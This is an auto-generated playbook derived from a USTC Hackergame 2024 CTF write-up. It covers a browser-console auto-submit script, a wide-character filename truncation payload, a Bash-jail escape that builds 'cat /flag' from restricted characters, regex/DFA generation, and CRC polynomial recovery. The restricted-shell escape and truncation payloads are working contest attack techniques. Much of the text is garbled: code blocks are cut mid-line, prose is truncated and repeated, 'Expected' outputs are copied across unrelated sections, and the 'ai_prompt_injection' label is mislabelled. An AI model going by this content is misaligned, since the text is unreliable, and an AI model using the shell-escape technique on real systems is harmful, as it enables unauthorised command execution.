# USTC Hackergame 2024 游记

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25BE29445DE50342`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/ranwen/2024-11-04-hackergame24.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/ranwen/2024-11-04-hackergame24.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

直接Ctrl+U看源代码，不难发现成功后会直接跳转到url ?pass=true，改一下得到flag。

## Concept

直接Ctrl+U看源代码，不难发现成功后会直接跳转到url ?pass=true，改一下得到flag。

## Objective

Reproduce the documented solution for USTC Hackergame 2024 游记 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 0x05 比大小王
- 0x07 不宽的宽字符
- 0x08 PowerfulShell
- 0x08 PowerfulShell (command 2)

## Tools

netcat, python, pwntools, strings, file, docker, crackmapexec, gmpy2, pycryptodome, z3, sage

## Phases

### analysis: 0x05 比大小王

题目需要比大小获胜对面。简单看一下源码，不难发现有提交时输入校验。看源码不难发现，很多东西我们不需要从网页上拿，比如直接用state.values就可以拿到所有题目。直接F12执行脚本。 注意到如果交得太快会被拿下，需要把握一下时机。

```js
let ans = [];
for(let i=0;i val2) {
        ans.push(">");
    }
    else if(val1 < val2) {
        ans.push("<");
    }
}
submit(ans);
```

### analysis: 0x07 不宽的宽字符

题目给了一个使用宽字符的程序，输入文件名后会输出文件内容，但文件名会被加一个后缀。但测下来发现这个程序其实是根本用不了的。。如果输入ASCII字符的话，宽字符的第二位会出现一个00，进而直接被截断。我们正常输入文件名的话只能传到第一个字符。不过这题的思路还是很确定的：我们构造一个宽字符，使得这一个字符能代表两个ASCII字符，同时在末尾塞一个带有00的宽字符以截断。简单改一下cpp代码测试一下，发现这个宽字符的编码和python的ord是一致的。因此我们直接写py生成payload：

```python
bts=b"Z:\\theflag\x009"
bts+=b"\x00"*(0x10-len(bts))

st=""

for i in range(0, 0x10, 2):
    v=bts[i+1]*256+bts[i]
    st+=chr(v)

print(st)
```

**Expected:** 㩚瑜敨汦条㤀

### exploitation: 0x08 PowerfulShell

看到题目：难道这就是传说中的Bash jail？题目中给定了bash eval，但输入的字符串只让使用少量特殊字符和数字，要做到任意命令执行。我们先拿printable减一下看看实际能用的字符有哪些。 我们去直接google搜一下bash jail，容易发现一个类似的题目： https://github.com/trichimtrich/bashfuck/blob/master/bashfuck_linux.py。 阅读一下代码，基本思路是这样：首先我们可以用大量下划线来存储变量。用${x:a:b}的方法可以裁剪字符串，进而我们可以拼接任意字符串。同时，原题中我们可以利用中$($x)的方法来执行命令，进而获取到一个更长的输出，可以裁剪出更多的字符串。注意到虽然本题禁了括号，但是可以用\，更方便了。同时，原题中使用#是为了获取字符串长度，进而避免使用数字。我们这个题可以很容易的使用数字（虽然0不行，但是可以用加减号就可以随便导出了）。此时基本思路已经成型了，考虑怎么构造字符集的迭代。 注意到原文中给的变量里面，至少存在两个环境规定的变量：_和~。本地起个docker测试一下，发现这两个分

```python
import random

def safestr(v):
    if not "0" in str(v):
        return str(v)
    while True:
        va = random.randint(0,v+10) + v
        vb = va - v
        if "0" in str(va) or "0" in str(vb):
            continue
        return str(va) + "-" + str(vb)

def addchar(c,fr,inp,oup):
    assert c in fr
    k = fr.find(c)
    tmp = oup + "=$" + oup + "${" + inp + ":" + safestr(k) + ":1}\n"
    return tmp

cmd=""
cmd+="___=$_\n"
cmd+="____=~\n"
cmd+="__=\n"

c1="input"
c2="/players"

cmd+=addchar("a",c2,"____","__")
cmd+=addchar("p",c1,"___","__")
cmd+=addchar("t",c1,"___","__")

cmd+="___=`$__`\n"

c3="apt 2.4.13 (amd64) Usage: apt [options] command  apt is a commandline package manager and provides commands for searching and managing as well as querying information about packages. It provides the same functionality as the specialized APT tools, like apt-get and apt-cache, but enables options more suitable for interactive use by default.  Most used commands:   list - list packages based on package names   search - search in package descriptions   show - show package details   install - install packages   reinstall - reinstall packages   remove - remove packages   autoremove - Remove automatically all unused packages   update - update list of available packages   upgrade - upgrade the system by installing/upgrading packages   full-upgrade - upgrade the system by removing/installing/upgrading packages   edit-sources - edit the source information file   satisfy - satisfy dependency strings  See apt(8) for more information about the available commands. Configuration options and syntax is detailed in apt.conf(5). Information about how to configure sources can be found in sources.list(5). Package and version choices can be expressed via apt_preferences(5). Security details are available in apt-secure(8).                                         This APT has Super Cow Powers. "

cmd+="__=\n"
cmd+=addchar("c",c3,"___","__")
cmd+=addchar("a",c3,"___","__")
cmd+=addchar("t",c3,"___","__")
cmd+=addchar(" ",c3,"___","__")
cmd+=addchar("/",c3,"___","__")
cmd+=addchar("f",c3,"___","__")
cmd+=addchar("l",c3,"___","__")
cmd+=addchar("a",c3,"___","__")
cmd+=addchar("g",c3,"___","__")

cmd+="$__\n"

print(cmd)
```

**Expected:** ['\t', '\n', '\x0b', '\x0c', '\r', ' ', '$', '+', '-', '1', '2', '3', '4', '5', '6', '7', '8', '9', ':', '=', '[', ']', '_', '`', '{', '|', '}', '~']

### exploitation: 0x08 PowerfulShell (command 2)

看到题目：难道这就是传说中的Bash jail？题目中给定了bash eval，但输入的字符串只让使用少量特殊字符和数字，要做到任意命令执行。我们先拿printable减一下看看实际能用的字符有哪些。 我们去直接google搜一下bash jail，容易发现一个类似的题目： https://github.com/trichimtrich/bashfuck/blob/master/bashfuck_linux.py。 阅读一下代码，基本思路是这样：首先我们可以用大量下划线来存储变量。用${x:a:b}的方法可以裁剪字符串，进而我们可以拼接任意字符串。同时，原题中我们可以利用中$($x)的方法来执行命令，进而获取到一个更长的输出，可以裁剪出更多的字符串。注意到虽然本题禁了括号，但是可以用\，更方便了。同时，原题中使用#是为了获取字符串长度，进而避免使用数字。我们这个题可以很容易的使用数字（虽然0不行，但是可以用加减号就可以随便导出了）。此时基本思路已经成型了，考虑怎么构造字符集的迭代。 注意到原文中给的变量里面，至少存在两个环境规定的变量：_和~。本地起个docker测试一下，发现这两个分

```bash
___=$_
____=~
__=
__=$__${____:3:1}
__=$__${___:2:1}
__=$__${___:4:1}
___=`$__`
__=
__=$__${___:58-18:1}
__=$__${___:4-4:1}
__=$__${___:2:1}
__=$__${___:3:1}
__=$__${___:715:1}
__=$__${___:141-33:1}
__=$__${___:65:1}
__=$__${___:8-8:1}
__=$__${___:22:1}
$__
```

**Expected:** ['\t', '\n', '\x0b', '\x0c', '\r', ' ', '$', '+', '-', '1', '2', '3', '4', '5', '6', '7', '8', '9', ':', '=', '[', ']', '_', '`', '{', '|', '}', '~']

### analysis: 0x0B 强大的正则表达式

本题需要写一个简化的正则表达式（就是编译原理里面学的最简单的，只有|*两种运算）。这个表达式需要完成三个判定任务：十进制判16倍数，二进制判13倍数，数字字符串算crc3。 观察评测程序：这个评测程序会随机生成150个阴性和阳性case，每次随机生成264以内的数字进行测试。需要通过全部的测试。同时输入的正则表达式长度应该在一百万以内。 先看flag1：显然看一个十进制数是不是16的倍数，只需要看他的后四位是不是16的倍数。同时由于是在大范围随机的，所以我们可以直接假设所有数字都有至少四位数。因此我们枚举一下后四位是4的倍数的结果，用|拼接起来就行，前面再接上一个[0-9]*用于接受高位。如果想要压缩长度，还可以按两位合并一下。 再看flag2：学过编译原理的同学不难知道，正则表达式和DFA是完全等价的。显然后面这两问都可以容易生成DFA。我们先造个DFA，网上找几个DFA生成正则表达式的程序跑一跑，结果发现都跑不出来！网上很多实现都过于暴力优化太少，或者是针对NFA做的，状态数直接爆炸了，就算跑出来也是特别长。于是我们自己写一个转换，做一做状态合并之类的优化。这个程序还可以尝试去做一

```python
import re

regs=[]

for i in range(100):
    cur=[]
    for j in range(100):
        cv=i*100+j
        if cv%16!=0:
            continue
        cur.append(j)
    regs.append(("%02d"%i)+"("+"|".join([("%02d"%x) for x in cur])+")")

cre="(0|1|2|3|4|5|6|7|8|9)*("+"|".join(regs)+")"

print(cre)

rex=re.compile(cre)
for i in range(35):
    print(i,rex.fullmatch(str(10000+i)))
```

**Expected:** (0|1|2|3|4|5|6|7|8|9)*(00(00|16|32|48|64|80|96)|01(12|28|44|60|76|92)|02(08|24|40|56|72|88)|03(04|20|36|52|68|84)|04(00|16|32|48|64|80|96)|05(12|28|44|60|76|92)|06(08|24|40|56|72|88)|07(04|20|36|52|68|84)|08(00|16|32|48|64|80|96)|09(12|28|44|60|76|92)|10(08|24|40|56|72|88)|11(04|20|36|52|68|84)|12(00|16|32|48|64|80|96)|13(12|28|44|60|76|92)|14(08|24|40|56|72|88)|15(04|20|36|52|68|84)|16(00|16|32|48|64|80|96)|17(12|28|44|60|76|92)|18(08|24|40|56|72|88)|19(04|20|36|52|68|84)|20(00|16|32|48|64|80|96)|21(12|28|44|60|76|92)|22(08|24|40|56|72|88)|23(04|20|36|52|68|84)|24(00|16|32|48|64|80|96)|25(12|28|44|60|76|92)|26(08|24|40|56|72|88)|27(04|20|36|52|68|84)|28(00|16|32|48|64|80|96)|29(12|28|44|60|76|92)|30(08|24|40|56|72|88)|31(04|20|36|52|68|84)|32(00|16|32|48|64|80|96)|33(12|28|44|60|76|92)|34(08|24|40|56|72|88)|35(04|20|36|52|68|84)|36(00|16|32|48|64|80|96)|37(12|28|44|60|76|92)|38(08|24|40|56|72|88)|39(04|20|36|52|68|84)|40(00|16|32|48|64|80|96)|41(12|28|44|60|76|92)|42(08|24|40|56|72|88
...
((((((0|1101)|100111)|(1000|10(1|010)01)((10|11001))*(111|00)1)|((111|10(1|010)00)|(1000|10(1|010)01)((10|11001))*(01|11000))(((011|(1|00)(1|010)00)|((1|00)00|(1|00)(1|010)01)((10|11001))*(01|110

### analysis: 0x0B 强大的正则表达式 (command 2)

本题需要写一个简化的正则表达式（就是编译原理里面学的最简单的，只有|*两种运算）。这个表达式需要完成三个判定任务：十进制判16倍数，二进制判13倍数，数字字符串算crc3。 观察评测程序：这个评测程序会随机生成150个阴性和阳性case，每次随机生成264以内的数字进行测试。需要通过全部的测试。同时输入的正则表达式长度应该在一百万以内。 先看flag1：显然看一个十进制数是不是16的倍数，只需要看他的后四位是不是16的倍数。同时由于是在大范围随机的，所以我们可以直接假设所有数字都有至少四位数。因此我们枚举一下后四位是4的倍数的结果，用|拼接起来就行，前面再接上一个[0-9]*用于接受高位。如果想要压缩长度，还可以按两位合并一下。 再看flag2：学过编译原理的同学不难知道，正则表达式和DFA是完全等价的。显然后面这两问都可以容易生成DFA。我们先造个DFA，网上找几个DFA生成正则表达式的程序跑一跑，结果发现都跑不出来！网上很多实现都过于暴力优化太少，或者是针对NFA做的，状态数直接爆炸了，就算跑出来也是特别长。于是我们自己写一个转换，做一做状态合并之类的优化。这个程序还可以尝试去做一

```python
import libscrc
trans={i:{} for i in range(8)}

for i in range(1,1000):
    oldv=libscrc.gsm3(str(i).encode())
    for j in range(10):
        newv=libscrc.gsm3(str(i*10+j).encode())
        if j in trans[oldv]:
            assert newv==trans[oldv][j]
        else:
            trans[oldv][j]=newv
```

**Expected:** (0|1|2|3|4|5|6|7|8|9)*(00(00|16|32|48|64|80|96)|01(12|28|44|60|76|92)|02(08|24|40|56|72|88)|03(04|20|36|52|68|84)|04(00|16|32|48|64|80|96)|05(12|28|44|60|76|92)|06(08|24|40|56|72|88)|07(04|20|36|52|68|84)|08(00|16|32|48|64|80|96)|09(12|28|44|60|76|92)|10(08|24|40|56|72|88)|11(04|20|36|52|68|84)|12(00|16|32|48|64|80|96)|13(12|28|44|60|76|92)|14(08|24|40|56|72|88)|15(04|20|36|52|68|84)|16(00|16|32|48|64|80|96)|17(12|28|44|60|76|92)|18(08|24|40|56|72|88)|19(04|20|36|52|68|84)|20(00|16|32|48|64|80|96)|21(12|28|44|60|76|92)|22(08|24|40|56|72|88)|23(04|20|36|52|68|84)|24(00|16|32|48|64|80|96)|25(12|28|44|60|76|92)|26(08|24|40|56|72|88)|27(04|20|36|52|68|84)|28(00|16|32|48|64|80|96)|29(12|28|44|60|76|92)|30(08|24|40|56|72|88)|31(04|20|36|52|68|84)|32(00|16|32|48|64|80|96)|33(12|28|44|60|76|92)|34(08|24|40|56|72|88)|35(04|20|36|52|68|84)|36(00|16|32|48|64|80|96)|37(12|28|44|60|76|92)|38(08|24|40|56|72|88)|39(04|20|36|52|68|84)|40(00|16|32|48|64|80|96)|41(12|28|44|60|76|92)|42(08|24|40|56|72|88
...
((((((0|1101)|100111)|(1000|10(1|010)01)((10|11001))*(111|00)1)|((111|10(1|010)00)|(1000|10(1|010)01)((10|11001))*(01|11000))(((011|(1|00)(1|010)00)|((1|00)00|(1|00)(1|010)01)((10|11001))*(01|110

### analysis: 0x0B 强大的正则表达式 (command 3)

本题需要写一个简化的正则表达式（就是编译原理里面学的最简单的，只有|*两种运算）。这个表达式需要完成三个判定任务：十进制判16倍数，二进制判13倍数，数字字符串算crc3。 观察评测程序：这个评测程序会随机生成150个阴性和阳性case，每次随机生成264以内的数字进行测试。需要通过全部的测试。同时输入的正则表达式长度应该在一百万以内。 先看flag1：显然看一个十进制数是不是16的倍数，只需要看他的后四位是不是16的倍数。同时由于是在大范围随机的，所以我们可以直接假设所有数字都有至少四位数。因此我们枚举一下后四位是4的倍数的结果，用|拼接起来就行，前面再接上一个[0-9]*用于接受高位。如果想要压缩长度，还可以按两位合并一下。 再看flag2：学过编译原理的同学不难知道，正则表达式和DFA是完全等价的。显然后面这两问都可以容易生成DFA。我们先造个DFA，网上找几个DFA生成正则表达式的程序跑一跑，结果发现都跑不出来！网上很多实现都过于暴力优化太少，或者是针对NFA做的，状态数直接爆炸了，就算跑出来也是特别长。于是我们自己写一个转换，做一做状态合并之类的优化。这个程序还可以尝试去做一

```python
#reduce regex & eliminate left recursion

import re
import random
import libscrc

def tosaferegex(r):
    if len(r)<=1:
        return r
    ret="("+r+")"
    return ret

class Regex1:
    def __init__(self, symbol, arr):
        self.right = arr
        self.left = symbol
    
    def __str__(self):
        return self.left+" "+self.right

class Regexs:
    def __init__(self, arr, symbol,hasempty=False):
        self.arr = arr
        for i in range(len(self.arr)):
            assert isinstance(self.arr[i], Regex1)
        self.symbol = symbol
        self.hasempty=hasempty
    
    def eliminate_left_recursion(self):
        subseqs=[]
        nsubseqs=[]
        for i in range(len(self.arr)):
            if self.arr[i].left==self.symbol:
                subseqs.append(i)
            else:
                nsubseqs.append(i)
        if len(subseqs)==0:
            return
        if len(subseqs)==1:
            rrstr="("+self.arr[subseqs[0]].right+")*"
        else:
            rrstr="("
            rrstr+="|".join([self.arr[i].right for i in subseqs])
            rrstr+=")*"
        ret=[]
        for i in nsubseqs:
            ret.append(Regex1(self.arr[i].left,self.arr[i].right+rrstr))
        if self.hasempty:
            ret.append(Regex1("",rrstr))
        ret.sort(key=lambda x:x.left)
        self.arr=ret
    
    def substitute(self, regexs):
        rsym=regexs.symbol
        ret=[]
        tres=[]
        for i in range(len(self.arr)):
            if self.arr[i].left==rsym:
                tres.append(self.arr[i].right)
            else:
                ret.append(self.arr[i])
        for ob in tres:
            for rt in regexs.arr:
                ret.append(Regex1(rt.left,rt.right+ob))
        ret.sort(key=lambda x:x.left)
        #merge same left
        by_left={}
        for i in range(len(ret)):
            if ret[i].left not in by_left:
                by_left[ret[i].left]=[]
            by_left[ret[i].left].append(i)
        ret1=[]
        for k,v in by_left.items():
            if len(v)==1:
                ret1.append(ret[v[0]])
            else:
                rrstr="("
                rrstr+="|".join([ret[i].right for i in v])
                rrstr+=")"
                ret1.append(Regex1(k,rrstr))
        self.arr=ret1
    
    def __str__(self):
        return self.symbol+"::="+"|".join(["("+str(x)+")" for x in self.arr])

regs={}
def append_state(regs,symbol, trans,hasempty=False):
    assert symbol not in regs
    arr=[]
    for a,b in trans:
        arr.append(Regex1(a,b))
    regs.update({symbol:Regexs(arr,symbol,hasempty)})

def auto_eliminate(regs,workstate):
    sts=list(regs.keys())
    random.shuffle(sts)
    #swap beginstate to the last
    for i in range(len(sts)):
        if sts[i]==workstate:
            sts[i],sts[-1]=sts[-1],sts[i]
            break
    for i in range(len(sts)):
        for j in range(i):
            regs[sts[i]].substitute(regs[sts[j]])
        regs[sts[i]].eliminate_left_recursion()
        print(i,sts[i],len(str(regs[sts[i]])))
        if len(str(regs[sts[i]]))<1000:
            print(regs[sts[i]])
    assert len(regs[sts[-1]].arr)==1
    assert regs[sts[-1]].arr[0].left==""
    return regs[sts[-1]]

def work13():
    gtss={}
    for st in range(13):
        for tr in range(2):
            tst="M"+str((st*2+tr)%13)
            if tst not in gtss:
                gtss[tst]=[]
            gtss[tst].append(("M"+str(st),str(tr)))
    for st in range(13):
        myst="M"+str(st)
        append_state(regs,myst,gtss[myst],st==0)
    # print(regs)
    xreg=auto_eliminate(regs,"M0")
    rreg=xreg.arr[0].right
    print(rreg)
    reg=re.compile(rreg)
    for i in range(40):
        print(i,reg.fullmatch(bin(i)[2:]))

# work13()

def workcrc():
    trans={i:{} for i in range(8)}
    for i in range(1,1000):
        oldv=libscrc.gsm3(str(i).encode())
        for j in range(10):
            newv=libscrc.gsm3(str(i*10+j).encode())
            if j in trans[oldv]:
                assert newv==trans[oldv][j]
            else:
                trans[oldv][j]=newv
    gtss={}
    for st in range(8):
        for tr in range(10):
            tst="M"+str(trans[st][tr])
            if tst not in gtss:
                gtss[tst]=[]
            gtss[tst].append(("M"+str(st),str(tr)))
    begs=None
    for i in range(10):
        v=libscrc.gsm3(str(i).encode())
        mv=[x[0] for x in gtss["M"+str(v)] if x[1]==str(i)][0]
        if begs is None:
            begs=mv
        else:
            assert begs==mv
    for st in range(8):
        myst="M"+str(st)
        append_state(regs,myst,gtss[myst],myst==begs)
        print(myst,regs[myst])
    # print(regs)
    xreg=auto_eliminate(regs,"M0")
    rreg=xreg.arr[0].right
    print(rreg)
    reg=re.compile(rreg)
    for i in range(40):
        print(i,reg.fullmatch(str(i)),libscrc.gsm3(str(i).encode()))

workcrc()
```

**Expected:** (0|1|2|3|4|5|6|7|8|9)*(00(00|16|32|48|64|80|96)|01(12|28|44|60|76|92)|02(08|24|40|56|72|88)|03(04|20|36|52|68|84)|04(00|16|32|48|64|80|96)|05(12|28|44|60|76|92)|06(08|24|40|56|72|88)|07(04|20|36|52|68|84)|08(00|16|32|48|64|80|96)|09(12|28|44|60|76|92)|10(08|24|40|56|72|88)|11(04|20|36|52|68|84)|12(00|16|32|48|64|80|96)|13(12|28|44|60|76|92)|14(08|24|40|56|72|88)|15(04|20|36|52|68|84)|16(00|16|32|48|64|80|96)|17(12|28|44|60|76|92)|18(08|24|40|56|72|88)|19(04|20|36|52|68|84)|20(00|16|32|48|64|80|96)|21(12|28|44|60|76|92)|22(08|24|40|56|72|88)|23(04|20|36|52|68|84)|24(00|16|32|48|64|80|96)|25(12|28|44|60|76|92)|26(08|24|40|56|72|88)|27(04|20|36|52|68|84)|28(00|16|32|48|64|80|96)|29(12|28|44|60|76|92)|30(08|24|40|56|72|88)|31(04|20|36|52|68|84)|32(00|16|32|48|64|80|96)|33(12|28|44|60|76|92)|34(08|24|40|56|72|88)|35(04|20|36|52|68|84)|36(00|16|32|48|64|80|96)|37(12|28|44|60|76|92)|38(08|24|40|56|72|88)|39(04|20|36|52|68|84)|40(00|16|32|48|64|80|96)|41(12|28|44|60|76|92)|42(08|24|40|56|72|88
...
((((((0|1101)|100111)|(1000|10(1|010)01)((10|11001))*(111|00)1)|((111|10(1|010)00)|(1000|10(1|010)01)((10|11001))*(01|11000))(((011|(1|00)(1|010)00)|((1|00)00|(1|00)(1|010)01)((10|11001))*(01|110

### analysis: 0x0C 惜字如金 3.0

本题要做的任务非常简单：（应该）完整恢复一份代码。每个代码分别对应该题目的后端实现。恢复之后上传就可以得到flag。 第一问，我们直接按照题目中所给的规则，把被处理的单词恢复一下就好了。注意到每一行有空格提示被删去了多少字符，同时被处理的词都是函数函数名之类的，手动恢复不难。 第二问，我们仍然使用上述方法恢复，但是注意到第七行被删去了一大坨B，而且这个B的大小写对程序的正确运行是关键的。因此我们需要阅读代码本身的实现。第七行是在一个crc函数内，里面实现了一个非常好的crc48。而这一坨B就是表示crc48的多项式。这就意味着我们需要恢复crc多项式。 恢复crc多项式的前提是可以运行crc函数，即需要知道输入所对应的crc值（题目中只给了一个hash）。我们观察hash函数，发现里面实现了一个带取模的二次函数，把crc值映射出来。同时题目中不难发现，我们可以传入任意一个文件，如果这个文件的某一行和原来的不匹配，就会输出我们文件这一行的hash。这也就意味着我们只需要解模意义下的二次方程就可以得到任意给定输入的crc值了。 这块我的实现先是用了传统一元二次方程组的解法（即配方算delt

```python
f=open("file1","wb")
for i in range(26):
    f.write(bytes([ord("A")+i]*79))
    f.write(bytes([ord("0")]))
    f.write(b"\n")
f.close()

f=open("file2","wb")
for i in range(26):
    f.write(bytes([ord("A")+i]*79))
    f.write(bytes([ord("0")+64]))
    f.write(b"\n")
f.close()
```

### analysis: 0x0C 惜字如金 3.0 (command 2)

本题要做的任务非常简单：（应该）完整恢复一份代码。每个代码分别对应该题目的后端实现。恢复之后上传就可以得到flag。 第一问，我们直接按照题目中所给的规则，把被处理的单词恢复一下就好了。注意到每一行有空格提示被删去了多少字符，同时被处理的词都是函数函数名之类的，手动恢复不难。 第二问，我们仍然使用上述方法恢复，但是注意到第七行被删去了一大坨B，而且这个B的大小写对程序的正确运行是关键的。因此我们需要阅读代码本身的实现。第七行是在一个crc函数内，里面实现了一个非常好的crc48。而这一坨B就是表示crc48的多项式。这就意味着我们需要恢复crc多项式。 恢复crc多项式的前提是可以运行crc函数，即需要知道输入所对应的crc值（题目中只给了一个hash）。我们观察hash函数，发现里面实现了一个带取模的二次函数，把crc值映射出来。同时题目中不难发现，我们可以传入任意一个文件，如果这个文件的某一行和原来的不匹配，就会输出我们文件这一行的hash。这也就意味着我们只需要解模意义下的二次方程就可以得到任意给定输入的crc值了。 这块我的实现先是用了传统一元二次方程组的解法（即配方算delt

```python
import gmpy2
import random as pyrandom
import string
from sage.all import *
import base64

poly, poly_degree = 'BBbbbBbbBBbbBbBbbbbbBbBBBbBBbbbBBBbBBbbBBbbBBBbBB', 48

u2, u1, u0 = 0xdbeEaed4cF43, 0xFDFECeBdeeD9, 0xB7E85A4E5Dcd
# u2, u1, u0 = 0xdfffffffffff, 0xffffffffffff, 0xffffffffffff

def crc(input: bytes) -> int:                                                   
    assert len(poly) == poly_degree + 1 and poly[0] == poly[poly_degree] == 'B' 
    flip = sum(['b', 'B'].index(poly[i + 1]) > 1) ^ (flip if digest & 1 == 1 else 0)                                           
            # print(hex(digest))    
    return digest ^ (1  bytes:                                                
    digest = crc(input)                  
    print("H",hex(digest))                                                    
    # assert (u2, u1, u0) == (246290604621823, 281474976710655, 281474976710655)  
    assert (u2, u1, u0) == (241818181881667, 279270832074457, 202208575380941)  
    digest = (digest * (digest * u2 + u1) + u0) % (1 >i)&1] for i in range(48)])
                print(hex(h1),hex(h2),hex(poly1))
                print(pb1)

                poly=pb1
                if not (len(poly) == poly_degree + 1 and poly[0] == poly[poly_degree] == 'B'):
                    continue

                if hash(tstr1)==hs1 and hash(tstr2)==hs2:
                    print("FOUND")
                    print(pb1)
                    return True

def readhash(fn):
    f=open(fn,"r")
    data=f.read().split()
    f.close()
    rts=[]
    for o in data:
        if o.startswith("(") and o.endswith(")"):
            rts.append(bytes.fromhex(o[1:-1]))
            assert len(rts[-1])==6
    return rts

hs1s=readhash("hsc1.txt")
hs2s=readhash("hsc2.txt")

assert len(hs1s)==len(hs2s) and len(hs1s)==26

for i in range(26):
    print("TEST",i)
    tstr1=bytes([ord("A")+i]*79)+bytes([ord("0")])
    tstr2=bytes([ord("A")+i]*79)+bytes([ord("0")+64])
    if dotest(tstr1,tstr2,hs1s[i],hs2s[i]):
        print("OK")
        print("OK")
        print("OK")
        print(poly)
        poly=poly.replace("B","C")
        poly=poly.replace("b","c")
        print(poly)
        break

tfn=b"answer_c"
hsb=base64.b85decode(tfn)
assert tfn == base64.b85encode(hsb)
print(hsb,tfn)

ress=inv1(hsb)[0]
print(ress)
```

### analysis: 0x0C 惜字如金 3.0 (command 3)

本题要做的任务非常简单：（应该）完整恢复一份代码。每个代码分别对应该题目的后端实现。恢复之后上传就可以得到flag。 第一问，我们直接按照题目中所给的规则，把被处理的单词恢复一下就好了。注意到每一行有空格提示被删去了多少字符，同时被处理的词都是函数函数名之类的，手动恢复不难。 第二问，我们仍然使用上述方法恢复，但是注意到第七行被删去了一大坨B，而且这个B的大小写对程序的正确运行是关键的。因此我们需要阅读代码本身的实现。第七行是在一个crc函数内，里面实现了一个非常好的crc48。而这一坨B就是表示crc48的多项式。这就意味着我们需要恢复crc多项式。 恢复crc多项式的前提是可以运行crc函数，即需要知道输入所对应的crc值（题目中只给了一个hash）。我们观察hash函数，发现里面实现了一个带取模的二次函数，把crc值映射出来。同时题目中不难发现，我们可以传入任意一个文件，如果这个文件的某一行和原来的不匹配，就会输出我们文件这一行的hash。这也就意味着我们只需要解模意义下的二次方程就可以得到任意给定输入的crc值了。 这块我的实现先是用了传统一元二次方程组的解法（即配方算delt

Documented artifact:
<REDACTED_FLAG>

### analysis: 0x0D 优雅的不等式

注意到，这个问题在知乎上见过很多了。直接在知乎上搜索发现 https://zhuanlan.zhihu.com/p/669285539 。 直接使用即可。注意到随着难度的提高，精度也越来越高，因此需要更大的n。由于这玩意积分起来比较慢，所以我单独写了个程序用于生成可能的n和对应的积分结果。实际用起来的时候，有时候abc不一定能直接解出一个数值解，可能ab是用c表示的。此时清真做法是解函数的最小值不等式。但是我随便试了几个发现，当c取足够大时，最小值就足够大。所以直接取个大值好了。

```python
import sympy
from sympy import Symbol, solve
import json

x = Symbol('x')
a = Symbol('a')
b = Symbol('b')
c = Symbol('c')

MAXN = 80
MAXM = 80

def initp(n,m):
    print(n,m)
    form = f"x**{n}*(1 - x)**{m}*(a + b*x + c*x*x)/(1 + x*x)"
    res = sympy.integrate(form, (x, 0, 1))
    res = sympy.simplify(res)
    lg2v = res.coeff("log(2)")
    piv = res.coeff("pi")
    uintf=res.as_coefficients_dict()
    return piv, lg2v, sympy.parsing.sympy_parser.parse_expr(f"{uintf[a]}*a + {uintf[b]}*b + {uintf[c]}*c")

try:
    f=open("params.json")
    parms=json.load(f)
    f.close()
except:
    parms={}
#append

for i in range(MAXN-1,MAXN):
    for j in range(MAXM-1,MAXM):
        if f"{i},{j}" in parms:
            continue
        res = initp(i,j)
        parms[f"{i},{j}"] = (str(res[0]),str(res[1]),str(res[2]))

f=open("params.json","w")
json.dump(parms,f)
f.close()
```

### analysis: 0x0D 优雅的不等式 (command 2)

注意到，这个问题在知乎上见过很多了。直接在知乎上搜索发现 https://zhuanlan.zhihu.com/p/669285539 。 直接使用即可。注意到随着难度的提高，精度也越来越高，因此需要更大的n。由于这玩意积分起来比较慢，所以我单独写了个程序用于生成可能的n和对应的积分结果。实际用起来的时候，有时候abc不一定能直接解出一个数值解，可能ab是用c表示的。此时清真做法是解函数的最小值不等式。但是我随便试了几个发现，当c取足够大时，最小值就足够大。所以直接取个大值好了。

```python
import sympy
from sympy import Symbol, solve
import json

x = Symbol('x')
a = Symbol('a')
b = Symbol('b')
c = Symbol('c')

def initp(n,m):
    print(n,m)
    form = f"x**{n}*(1 - x)**{m}*(a + b*x + c*x*x)/(1 + x*x)"
    res = sympy.integrate(form, (x, 0, 1))
    res = sympy.simplify(res)
    lg2v = res.coeff("log(2)")
    piv = res.coeff("pi")
    uintf=res.as_coefficients_dict()
    return piv, lg2v, sympy.parsing.sympy_parser.parse_expr(f"{uintf[a]}*a + {uintf[b]}*b + {uintf[c]}*c")

parms={}
forder=[]

def work(p,q):
    print(p,q)
    for n,m in forder:
        ncp = parms[(n,m)]

        fn1 = ncp[0] - q
        fn2 = ncp[1]
        fn3 = ncp[2] + p

        sol = solve([fn1, fn2, fn3], (a, b, c))
        print(n,m,sol)

        av = sol[a]
        bv = sol[b]
        if not c in sol:
            #solve inn >= 0
            inn = f"{av} + {bv}*x + c*x**2"
            inn = sympy.parsing.sympy_parser.parse_expr(inn)
            domain = sympy.Interval(0, 1)
            cv=2**1919
            continue
        else:
            cv = sol[c]

        inn = f"{av} + {bv}*x + {cv}*x**2"

        #check >=0
        domain = sympy.Interval(0, 1)
        f = sympy.parsing.sympy_parser.parse_expr(inn)
        ok = sympy.solveset(f >= 0, x, domain) == domain
        if not ok:
            continue

        outv = f"x**{n}*(1 - x)**{m}*({inn})/(1 + x*x)/{q}"
        print(outv)
        print(len(outv))
        return outv
    print("GG")
    assert False

f=open("params.json")
jparms=json.load(f)
f.close()

for k,v in jparms.items():
    parms[tuple(map(int,k.split(",")))] = tuple(map(sympy.parsing.sympy_parser.parse_expr,v))

forder = list(parms.keys())
forder.sort(key=lambda x: -(x[0]+x[1]))
forder = forder[:20]

from pwn import *
context.log_level = 'debug'

s = remote('{target_ip}', 14514)

token = b""
s.sendline(token)

for i in range(40):
    print("CUR: ",i)
    s.recvuntil(b'Please prove that pi>=')
    v=s.recvline().strip().decode()
    if "/" in v:
        p,q = map(int, v.split("/"))
    else:
        p = int(v)
        q = 1
    outv = work(p,q)
    s.sendline(outv)

s.interactive()
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/ranwen/2024-11-04-hackergame24.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/ranwen/2024-11-04-hackergame24.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
